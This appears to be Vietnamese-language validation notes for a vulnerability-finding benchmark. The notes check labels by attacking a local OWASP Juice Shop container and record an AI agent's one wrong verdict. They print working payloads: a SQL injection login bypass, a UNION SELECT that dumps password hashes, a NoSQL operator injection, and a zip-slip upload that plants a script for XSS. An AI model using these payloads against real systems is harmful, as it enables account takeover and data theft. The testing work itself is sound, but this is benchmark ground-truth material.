# Kiểm chứng bằng thực nghiệm

Nhãn trong `juice_shop.json` được gán bằng cách đọc code. Các ca dưới đây được kiểm lại bằng
cách chạy thật OWASP Juice Shop (image build từ commit `2ce4a9b3f`, container cục bộ,
`NODE_ENV=unsafe` tức `safetyMode: disabled`), gửi yêu cầu HTTP và quan sát phản hồi.
Không dựa vào kết luận của agent khi chọn ca hay khi đọc kết quả.

## #60 — SQL injection, login (true_positive)

```
POST /rest/user/login {"email":"admin@juice-sh.op' --","password":"x"}
```

Đăng nhập thành công vào tài khoản admin mà không cần biết mật khẩu; JWT trả về giải mã có
`"role":"admin"`.

## #69 — SQL injection, search (true_positive)

```
GET /rest/products/search?q=')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--
```

Trả về email và mã băng MD5 mật khẩu của mọi user, gồm `admin@juice-sh.op`, `jim@juice-sh.op`,
`bender@juice-sh.op`, không cần đăng nhập.

## #57, #58 — NoSQL operator injection, like review (true_positive)

```
POST /rest/products/reviews (đã đăng nhập) {"id": {"$ne": null}}
```

Server chọn nhầm review đầu tiên khớp điều kiện `_id != null` thay vì review client định nhắm
tới, chứng minh selector không giới hạn vào một id cụ thể.

## #78 — XSS, video phụ đề (true_positive)

Hai bước, cả hai đều khai thác được:

1. **Ghi đè file** qua zip-slip ở `extractZipBuffer` (`routes/fileUpload.ts`): upload file zip có
   entry `../../frontend/dist/frontend/assets/public/videos/owasp_promo.vtt`, nội dung chứa
   `</script><script>alert('xss')</script>`. Request `POST /file-upload` trả `204`.
2. **Chạy script khi xem trang:** `GET /promotion` trả về đúng
   `<script id="subtitle" ...>WEBVTT ... </script><script>alert('xss')</script>`, tức script chèn
   vào chạy được.

Agent (cấu hình C) kết luận ca này là `false_positive` vì chỉ đọc đoạn code đọc file, không thấy
đường ghi đè từ route upload. Đây là ca duy nhất agent kết luận sai so với thực nghiệm; giữ
nguyên nhãn `true_positive`.

## #51 (đại diện nhóm Sequelize: #40–#54, #61–#66, #75–#76) — false_positive

```
GET /api/Deliverys/') ;--
GET /api/Deliverys/1 OR 1=1
```

Cả hai trả `{"status":"error"}` (not found), không có lỗi SQL hay dữ liệu lạ: Sequelize tham số
hóa giá trị trong `where` như nhãn đã ghi.

## #93 — XSS, placeholder email (false_positive)

Đăng ký user với email `b b"onfocus="alert(1)@x.com`, đăng nhập, xem `GET /dataerasure`:

```
placeholder=b b&quot;onfocus&#x3D;&quot;alert(1)@x.com
```

`{{userEmail}}` của Handlebars escape `"` và `=`, nên không tạo được thuộc tính sự kiện. Dấu
cách chỉ tách ra một "thuộc tính" rỗng vô hại, đúng như nhãn.

## Chưa kiểm bằng thực nghiệm

23 finding còn lại (đa số là Sequelize `where` tham số hóa, cùng dạng với #51) chỉ được kiểm
bằng đọc code, không chạy thực tế từng cái. #70–#73 (phụ thuộc challenge bật/tắt) cũng chưa thử
cả hai nhánh.
